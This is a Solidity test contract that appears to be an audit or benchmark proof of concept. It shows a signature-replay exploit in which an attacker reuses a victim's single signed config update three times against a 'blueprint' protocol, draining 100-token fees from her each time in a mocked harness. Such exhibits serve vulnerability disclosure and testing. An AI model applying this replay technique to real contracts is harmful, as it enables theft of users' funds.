// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L01_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant FEE = 100e18;
    uint256 private constant REPLAYS = 3;

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _createDeployment(address alice) private returns (bytes32 pid, bytes32 reqId) {
        pid = keccak256("project-alice-replay");
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address alice = vm.addr(ALICE_PK);
        address attacker = address(0xB0B);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _setupProtocol();

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        (bytes32 pid, bytes32 reqId) = _createDeployment(alice);

        string memory cfg = "updated-config";
        bytes memory sig = _signUpdate(pid, cfg);

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 aliceBefore = mockToken.balanceOf(alice);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        vm.startPrank(attacker);
        for (uint256 i = 0; i < REPLAYS; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), pid, reqId, cfg, sig
            );
        }
        vm.stopPrank();

        uint256 expectedLoss = FEE * REPLAYS;
        assertEq(mockToken.balanceOf(alice), aliceBefore - expectedLoss, "victim not drained");
        assertEq(mockToken.balanceOf(feeWallet), feeBefore + expectedLoss, "fee not collected");
    }
}
